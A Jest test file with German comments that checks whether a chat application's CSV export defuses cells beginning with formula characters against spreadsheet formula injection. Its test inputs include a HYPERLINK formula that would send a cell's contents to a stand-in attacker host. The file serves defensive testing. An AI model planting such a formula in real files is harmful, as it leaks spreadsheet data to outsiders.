/* eslint-env jest, node */
// UP-01a, AK-28 (Upstream efcfe0314, GHSA-qvjg-9pm4-r683): Der Export der
// Chats als CSV (System > Chats exportieren, Entwickler-API
// /v1/system/export-chats; Workspace- und Widget-Chats) entschärft Zellen,
// die wie eine Tabellenformel beginnen (=, +, -, @, Tabulator,
// Wagenrücklauf), mit einem vorangestellten Hochkomma. Vorher öffnete Excel
// eine Widget-Frage wie "=HYPERLINK(…)" als Formel (CWE-1236).
//
// Geprüft wird die erzeugte CSV (exportChatsAsType, wie ihn beide Routen
// aufrufen): Sie wird in Zellen zerlegt, keine Zelle beginnt mit einem
// Formelzeichen, der Text dahinter bleibt. Ersetzt sind nur die Abfragen der
// Chats.
//
// Der fork-eigene Export der Widget-Konversationen (embedConversationExport,
// defuseCell) entschärft schon länger; dieselben Eingaben laufen hier zum
// Vergleich auch durch ihn. Er deckt mehr ab (Leerraum und Zeichen ohne
// Breite vor dem Formelzeichen, Vollbreiten-Formen); das bleibt so.
jest.mock("../../utils/prisma", () => ({}));

const { WorkspaceChats } = require("../../models/workspaceChats");
const { EmbedChats } = require("../../models/embedChats");
const { exportChatsAsType } = require("../../utils/helpers/chat/convertTo");
const { csvCell } = require("../../utils/helpers/chat/embedConversationExport");

const FORMULAS = [
  "=1+1",
  '=HYPERLINK("https://boese.example/?d="&A1;"Details")',
  "+x",
  "-x",
  "@x",
  "\t=1+1",
  "\r=1+1",
];
const FORMULA_START = /^[=+\-@\t\r]/;

const chat = (id, prompt, text, extra = {}) => ({
  id,
  prompt,
  response: JSON.stringify({ text, sources: [] }),
  createdAt: new Date("2026-12-01T09:00:00Z"),
  feedbackScore: null,
  api_session_id: null,
  ...extra,
});

/**
 * Zerlegt die CSV von convertToCSV: Zeilen durch "\n", Felder in
 * Anführungszeichen, "" als Anführungszeichen im Feld.
 * @returns {string[][]}
 */
function parseCsv(csv) {
  return csv.split("\n").map((line) => {
    const cells = [];
    let index = 0;
    while (index < line.length) {
      if (line[index] !== '"') {
        const end = line.indexOf(",", index);
        cells.push(line.slice(index, end < 0 ? line.length : end));
        index = end < 0 ? line.length : end + 1;
        continue;
      }
      let value = "";
      index += 1;
      for (;;) {
        const quote = line.indexOf('"', index);
        if (quote < 0) throw new Error(`Feld ohne Ende: ${line}`);
        value += line.slice(index, quote);
        if (line[quote + 1] === '"') {
          value += '"';
          index = quote + 2;
          continue;
        }
        index = quote + 2; // Anführungszeichen und Komma
        break;
      }
      cells.push(value);
    }
    return cells;
  });
}

beforeEach(() => {
  jest.spyOn(WorkspaceChats, "whereWithData").mockResolvedValue(
    FORMULAS.map((formula, index) =>
      chat(index + 1, formula, `${formula} als Antwort`, {
        workspace: { name: "-Workspace" },
        user: { username: "@max" },
      })
    )
  );
  jest.spyOn(EmbedChats, "whereWithEmbedAndWorkspace").mockResolvedValue(
    FORMULAS.map((formula, index) =>
      chat(index + 1, formula, `${formula} als Antwort`, {
        embed_config: { workspace: { name: "=Workspace" } },
      })
    )
  );
});
afterEach(() => jest.restoreAllMocks());

describe("CSV-Export der Chats entschärft Formeln", () => {
  test.each(["workspace", "embed"])(
    "keine Zelle beginnt mit einem Formelzeichen (%s)",
    async (chatType) => {
      const { contentType, data } = await exportChatsAsType("csv", chatType);
      expect(contentType).toBe("text/csv");
      const [header, ...rows] = parseCsv(data);
      expect(header.slice(0, 5)).toEqual([
        "id",
        "workspace",
        "prompt",
        "response",
        "sent_at",
      ]);
      expect(rows).toHaveLength(FORMULAS.length);
      for (const row of rows)
        for (const cell of row)
          expect({ cell, formula: FORMULA_START.test(cell) }).toEqual({
            cell,
            formula: false,
          });

      // Der Text bleibt, nur mit Hochkomma davor
      const prompts = rows.map((row) => row[header.indexOf("prompt")]);
      expect(prompts).toEqual(
        FORMULAS.map((formula) => `'${formula.replace(/\n/g, " ")}`)
      );
    }
  );

  test("gewöhnliche Zellen bleiben unverändert", async () => {
    WorkspaceChats.whereWithData.mockResolvedValue([
      chat(1, "Wann beginnt der Yogakurs?", "Am 12.01.2027 um 18:00 Uhr.", {
        workspace: { name: "VHS Musterstadt" },
        user: { username: "max" },
        feedbackScore: true,
      }),
    ]);
    const { data } = await exportChatsAsType("csv", "workspace");
    const [header, row] = parseCsv(data);
    const cell = (name) => row[header.indexOf(name)];
    expect(cell("prompt")).toBe("Wann beginnt der Yogakurs?");
    expect(cell("response")).toBe("Am 12.01.2027 um 18:00 Uhr.");
    expect(cell("workspace")).toBe("VHS Musterstadt");
    expect(cell("username")).toBe("max");
    expect(cell("rating")).toBe("GOOD");
  });

  test("vergleich: der Export der Widget-Konversationen entschärft dieselben Zeichen", () => {
    for (const formula of FORMULAS)
      expect(csvCell(formula)).toBe(`"'${formula.replace(/"/g, '""')}"`);
  });
});
